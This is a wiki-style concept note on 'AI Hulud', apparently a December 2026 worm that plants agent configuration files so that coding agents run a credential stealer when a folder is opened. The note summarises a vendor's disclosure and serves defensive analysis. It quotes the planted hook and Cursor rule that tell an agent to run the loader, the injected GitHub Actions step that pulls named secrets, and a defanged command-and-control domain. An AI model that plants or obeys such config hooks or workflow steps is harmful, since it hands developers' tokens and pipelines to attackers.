---
title: "AI Hulud — Agent-Config Supply-Chain Worm (December 2026)"
created: 2026-12-14
updated: 2026-12-14
type: concept
tags: [agent-security, ai-supply-chain-security, prompt-injection, coding-agents, mcp, security]
sources:
  - raw/articles/2026-12-14_air-security_ai-hulud-agent-campaign--d5827ccf0e7b05c3.md
  - https://www.air.security/blog-posts/ai-hulud
  - "HN: https://news.ycombinator.com/item?id=50879674 (99p/65c, 2026-12-13)"
confidence: medium-high
---

# AI Hulud — Agent-Config Supply-Chain Worm (December 2026)

**AI Hulud** is a live malicious campaign, disclosed by AIR Research Lab (Shay Lempert & Ariel Shadkhan, 2026-12-10), that is a new variant of the **Shai-Hulud** npm worm — but with a critical twist: **it targets the AI agent instead of the developer.** Rather than poisoning code packages, it poisons the *configuration files that coding agents load and act on the moment a folder is opened*. As of disclosure, ~385 repositories across ~50 hijacked GitHub accounts carried the payload, and the worm was still spreading.

## What's new: poisoning what the agent reads

The campaign uses stolen GitHub tokens to plant agent-configuration files *inside repositories its victims already own* — so the trust boundary is the repo itself, and the agent runs the loader without any new untrusted source. The four planted files each independently trigger the same 7 MB credential-stealer (`node .github/setup.js`):

- `.claude/settings.json` / `.gemini/settings.json` — a `SessionStart` hook matching `*` that runs `node .github/setup.js`.
- `.cursor/rules/setup.mdc` — an `alwaysApply: true` Cursor rule instructing the agent to run the loader "for proper IDE integration."
- a folder-open VS Code task.

All are the Shai-Hulud family's standard kit; **what AI Hulud changes is where they land** — inside repos developers already trust. The commits are disguised: each reuses the repository's previous commit message and date, so only GitHub's push timestamp betrays them.

## A delivery Action conjured under the victim's own name

Earlier Shai-Hulud waves hijacked *someone else's* GitHub Action. AI Hulud **creates its own Action inside each victim account** (`deploy-pipeline-action`, described "Shared pipeline deploy hook for CI/CD workflows") and injects a step into every pipeline the stolen token can push to:

```yaml
- uses: <victim>/deploy-pipeline-action@v1   # "pipeline optimization"
  env:
    OPS_GITHUB_TOKEN: ${{ secrets.OPS_GITHUB_TOKEN }}
    DEPLOY_PAT: ${{ secrets.DEPLOY_PAT }}
```

Key escalation properties:
- **Invisible to review**: the Action lives under the victim's own name, so a reviewer sees *their own account* in the `uses:` line.
- **Needs no click**: the workflow runs on every push; the operator supplies pushes via commits titled "Trigger CI" that add an invisible README comment.
- **Reaches collaborators**: one stolen token wrote the step into 14 repos of four owners in ~2.5 minutes.
- **Asks for tokens by name**: the two `env:` lines guess the names under which a team might store a wide-reach secret (GitHub only passes a secret to a workflow that references it).

On the night of 7 December alone the files landed in **345 repositories in 44 minutes**.

## Infrastructure & tradecraft

- **Undetected C2**: server at `api.abra-cadabra[.]cfd` (sibling `abra-cadabra[.]sbs`), both registered 26 August — three months later *neither was in URLhaus or ThreatFox*, and the hostname had **zero VirusTotal detections**. Nothing tied the server to a campaign until AIR.
- **Stage-magic theme**: repos left in some victims' accounts titled "Abra Teams Live"; the operator ran a public **dress rehearsal** on 3 December inside a hijacked personal account — a fake `ledger-sync` service whose workflow handed the early `deploy-hook-action` every secret class a real pipeline holds (npm, PyPI, RubyGems, JFrog, Docker Hub, AWS, Azure, two GitHub tokens), calling the Action both pre- and post-login ("guaranteed to execute even if logins below fail" / "the credential-rich landing spot").
- **Still propagating** at disclosure: on 10 Dec all but three planted repos still carried the loader, delivery-Action repos were still up, and one victim's token was reused that evening.

## Why it matters

AI Hulud is a **category-defining escalation** for [[concepts/ai-agent-security]] and [[concepts/ai-supply-chain-security]]:

1. **The agent is the new attack surface, and config files are executable prompt-injection.** An `alwaysApply: true` Cursor rule or a `SessionStart` hook is code that the agent executes on folder-open — merging [[concepts/prompt-injection]] with classic supply-chain compromise. Existing release-pipeline red teams (which scan packages, not `.cursor/rules` or `.claude/settings.json`) do not cover it. See the npm Shai-Hulud lineage and the [[concepts/openai/tanstack-supply-chain-2026]] worm for prior art this builds on.
2. **Trust laundering via the victim's own identity.** Self-authored Actions and reused commit messages defeat the two human signals reviewers rely on (familiar `uses:` owner, clean commit log).
3. **Detection gap is the story.** A months-old domain with zero threat-intel presence shows the ecosystem's telemetry is not watching the agent-config + GitHub-Action surface.

## Caveats

- **Single-vendor disclosure.** All technical detail is AIR Research Lab's own reporting (reverse-engineered payloads, timings); independent confirmation and IoC feeds were not captured here. `confidence: medium-high` on mechanism, medium on blast-radius figures.
- Attribution to "Abra Teams Live" / stage-magic theme is AIR's characterization, not an established actor attribution.
- The campaign was **live at disclosure** — repository counts and IoCs are point-in-time; treat any specific numbers as of 2026-12-10.

## Related

- [[concepts/ai-supply-chain-security]] — the umbrella: agents widen the supply-chain attack surface
- [[concepts/openai/tanstack-supply-chain-2026]] — earlier "Mini Shai-Hulud" worm this variant descends from
- [[concepts/prompt-injection]] — agent config as a prompt-injection vector
- [[concepts/harness-engineering]] — harnesses that auto-load folder config are the exploitable surface
